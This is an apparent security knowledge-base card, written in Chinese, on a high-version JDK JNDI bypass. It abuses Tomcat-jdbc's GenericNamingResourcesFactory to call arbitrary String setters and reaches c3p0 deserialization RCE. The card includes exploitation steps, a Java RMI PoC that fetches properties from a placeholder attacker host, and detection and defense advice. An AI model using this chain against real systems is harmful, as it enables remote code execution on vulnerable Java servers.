---
id: web-java-deser-jndi-genericnamingresources-setter-systemprops-c3p0
title: JNDI 本地工厂 GenericNamingResourcesFactory 任意 String setter：SystemConfiguration 改系统属性救不回 trustURLCodebase，改走 c3p0 setUserOverridesAsString 反序列化
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: jndi-local-factory-genericnamingresources-string-setter
tags:
- java
- jndi
- rmi
- high-version
- local-factory
- tomcat-jdbc
- system-properties
- c3p0
- deserialization
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1029
  verified_at: '2026-12-10T06:23:22+08:00'
  notes: 已对照原文与图47-52核对：GenericNamingResourcesFactory按RefAddr名反射调用单String setter（set+capitalize）、SystemConfiguration.setSystemProperties成功写系统属性、RegistryContext.trustURLCodebase为static final类初始化缓存导致二次lookup仍false、c3p0 WrapperConnectionPoolDataSource.setUserOverridesAsString被反射调用（图52调用栈）均与原文一致；readObject命令执行未在原文演示，卡片已如实说明；原文无受影响版本；PoC未在仓库环境执行。
url: /docs/web/java/deserialization/jndi/web-java-deser-jndi-genericnamingresources-setter-systemprops-c3p0/
draft: false
kb_aliases:
- org.apache.tomcat.jdbc.naming.GenericNamingResourcesFactory
- GenericNamingResourcesFactory setProperty
- SystemConfiguration setSystemProperties
- trustURLCodebase 静态缓存
- c3p0 setUserOverridesAsString
- JNDI 任意 setter 调用
---

## 一句话结论

JDK 高版本 JNDI 中，只要 classpath 有 `tomcat-jdbc` 的 `org.apache.tomcat.jdbc.naming.GenericNamingResourcesFactory`，Reference 的 `className` 指向任意带单参数 String setter 的类，工厂就会按 RefAddr 名反射调用 `set<Name>(String)`：可用 commons-configuration2 的 `SystemConfiguration.setSystemProperties(URL)` 设置 JVM 系统属性（如把 `trustURLCodebase` 改 true），但这对同进程立即生效的远程类加载**无效**——`RegistryContext.trustURLCodebase` 与 `VersionHelper.TRUST_URL_CODE_BASE` 都是类初始化时读取一次的静态字段；最终应改用有危害的 setter（如 c3p0 `setUserOverridesAsString`）直接进入反序列化 RCE。

## 原理

- `GenericNamingResourcesFactory.getObjectInstance`：用 `ref.getClassName()` 通过 `ClassLoaderUtil.loadClass`（自身类加载器 + TCCL）加载类并 `newInstance()`，然后遍历 Reference 的全部 `RefAddr`，逐个调用 `setProperty(o, addr.getType(), addr.getContent())`；找不到 setter 只打 debug 日志。
- `setProperty`：`setter = "set" + capitalize(name)`，遍历 `o.getClass().getMethods()`，匹配「方法名等于 setter 且只有一个 `java.lang.String` 参数」的方法并 `Method.invoke(o, value)`。因此它等价于「以攻击者选择的 bean 为 this，调用任意单 String 参数 setter」。
- `org.apache.commons.configuration2.SystemConfiguration#setSystemProperties(String fileName)`（commons-configuration 老包同名类行为类似）把参数构造成 URL 读取 properties 文件，逐条 `System.setProperty`。原文用它把 `com.sun.jndi.rmi.object.trustURLCodebase`、`com.sun.jndi.ldap.object.trustURLCodebase` 设为 true，第一次 lookup 后调试日志确认属性已写入。
- 但第二次 lookup 仍无法远程加载，原因有二：
  - `com.sun.jndi.rmi.registry.RegistryContext.trustURLCodebase` 是 `static final`，在类静态初始化时读取一次 `com.sun.jndi.rmi.object.trustURLCodebase`（取不到默认 false），之后改系统属性不再影响；
  - 即使过了这一步，`VersionHelper.TRUST_URL_CODE_BASE`（决定 `loadClass(factoryName, codebase)` 是否真正远程加载）同样是类初始化时读取的静态字段，`loadClass` 仍返回 null。
- 因此正确利用方向不是「翻转信任开关」，而是直接选一个有危害的 String setter。原文改用 c3p0：`Reference("com.mchange.v2.c3p0.WrapperConnectionPoolDataSource", "org.apache.tomcat.jdbc.naming.GenericNamingResourcesFactory", null)` + `StringRefAddr("userOverridesAsString", <hex payload>)`；工厂的 `setProperty` 反射调用 `setUserOverridesAsString(String)`，c3p0 内部经 `VetoableChangeSupport.fireVetoableChange → parseUserOverridesAsString → SerializableUtils.fromByteArray → ObjectInputStream.readObject` 触发本地 gadget 反序列化（原文调用栈已停在 setter 内，后续为标准的 c3p0 反序列化 sink）。

## 触发条件

- 存在用户可控的 JNDI `lookup`（RMI/LDAP），攻击者可绑定/返回 `Reference`。
- 目标 JDK 高版本，`trustURLCodebase` 默认 false；本地工厂分支可用。
- 目标 classpath 含 `tomcat-jdbc`（提供 `GenericNamingResourcesFactory`），以及 commons-configuration2/commons-configuration（SystemConfiguration 路线）或 c3p0（反序列化路线）之一。
- 目标 bean 类存在「单 String 参数、内部有危害」的 setter；c3p0 路线还要求 classpath 上有可用的反序列化 gadget。
- `ObjectFactoriesFilter` 未拦截该工厂；JDK21 的 RMI 路径另有 `checkRmiFilter`，只允许 `jdk.naming.rmi/com.sun.jndi.rmi.**` 前缀，届时 RMI 本地工厂路线失效（LDAP 路径仍受 factoriesFilter 约束）。

## 利用步骤

1. 确认 JNDI 入口与 classpath（tomcat-jdbc、c3p0 或 commons-configuration2）。
2. 路线 A（探测/理解）：RMI 绑定 `Reference("org.apache.commons.configuration2.SystemConfiguration", "org.apache.tomcat.jdbc.naming.GenericNamingResourcesFactory", null)`，RefAddr `systemProperties=<攻击者 properties 文件 URL>`；受害者第一次 lookup 后系统属性被改写。再次 lookup 远程类加载仍失败，验证静态缓存结论。
3. 路线 B（落地）：本地生成 c3p0 所需 hex 序列化 payload（`HexAsciiSerializedMap` 格式），RMI 绑定 `Reference("com.mchange.v2.c3p0.WrapperConnectionPoolDataSource", "org.apache.tomcat.jdbc.naming.GenericNamingResourcesFactory", null)`，RefAddr `userOverridesAsString=<hexpayload>`。
4. 受害者 lookup 后工厂加载 c3p0 bean 并反射调用 `setUserOverridesAsString`，进入 `readObject` 执行 gadget。

## PoC

```java
import com.sun.jndi.rmi.registry.ReferenceWrapper;
import javax.naming.Reference;
import javax.naming.StringRefAddr;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;

public class jndibypass {
    public static void main(String[] args) throws Exception {
        Registry registry = LocateRegistry.createRegistry(1099);

        // 路线 A：改系统属性（无法翻转已初始化的 trustURLCodebase 静态字段）
        Reference refA = new Reference("org.apache.commons.configuration2.SystemConfiguration",
                "org.apache.tomcat.jdbc.naming.GenericNamingResourcesFactory", null);
        refA.add(new StringRefAddr("systemProperties", "http://attacker:6666/systemProperties"));
        registry.bind("Object", new ReferenceWrapper(refA));

        // 路线 B：反射调用 c3p0 危险 setter，进入反序列化
        Reference refB = new Reference("com.mchange.v2.c3p0.WrapperConnectionPoolDataSource",
                "org.apache.tomcat.jdbc.naming.GenericNamingResourcesFactory", null);
        refB.add(new StringRefAddr("userOverridesAsString", hexexp)); // hexexp 为恶意 hex 序列化 payload
        registry.bind("Object2", new ReferenceWrapper(refB));
    }
}
```

说明：原文以调试方式确认 `SystemConfiguration` 成功写入系统属性、第二次 lookup 仍为 false（静态字段缓存）、c3p0 setter 被 `setProperty` 反射调用；最终 readObject 的 RCE 为 c3p0 标准 sink，原文未展示弹窗，PoC 未在本仓库环境执行。

## 变体与关联

- bean/setter 变体：任何「单 String 参数、内部触发反序列化/表达式/文件加载」的 setter 均可作为 sink，如 c3p0 `setUserOverridesAsString`、`JavaBeanObjectFactory` 覆盖属性、配置类 `setConfigLocation` 等；`SystemConfiguration` 系列仅适合改属性/做后续链铺垫。
- 工厂变体：`org.apache.naming.factory.BeanFactory` 同样能按 RefAddr 名调 setter（Tomcat 8.5.79+ 移除 `forceString` 后仍保留该行为），见关联卡；`GenericNamingResourcesFactory` 的特点是不要求 `ResourceRef` 子类型、直接以 `factoryClassName` 指定即可。
- 关联卡片：[[web-java-deserialization-jndi-tomcat-resourcefactory-factory-refaddr-second-injection]]（经 Tomcat ResourceFactory 的 `factory` RefAddr 二次加载到 GenericNamingResourcesFactory 覆盖系统属性的白名单绕过版本）；[[web-java-deserialization-jndi-tomcat-beanfactory-setter-forcestring-removed]]（BeanFactory 版本的 setter → c3p0 反序列化）；[[web-java-deserialization-jndi-high-version-c3p0-javabeanobjectfactory]]（c3p0 自带 JavaBeanObjectFactory 路线）。
- 边界：`System.setProperty` 只影响之后才初始化的类；`trustURLCodebase`、`TRUST_URL_CODE_BASE` 这类 static final 缓存在 JVM 生命周期内不会被改写，这是「改属性救不回远程类加载」的根本原因。

## 检测与防御

- 防御：禁止不可信 JNDI lookup；`jdk.jndi.object.factoriesFilter` 白名单限制本地工厂；升级到启用 JDK21 `checkRmiFilter` 的版本并优先禁 RMI/LDAP 协议。
- 防御：移除不必要的 tomcat-jdbc、c3p0、commons-configuration 依赖；监控 `System.setProperty` 来源。
- 检测：JNDI 流量出现 `GenericNamingResourcesFactory`、`SystemConfiguration`、`WrapperConnectionPoolDataSource`、`userOverridesAsString`；运行期系统属性被远程 properties 文件批量改写；c3p0 `parseUserOverridesAsString` 的 `readObject` 调用栈。
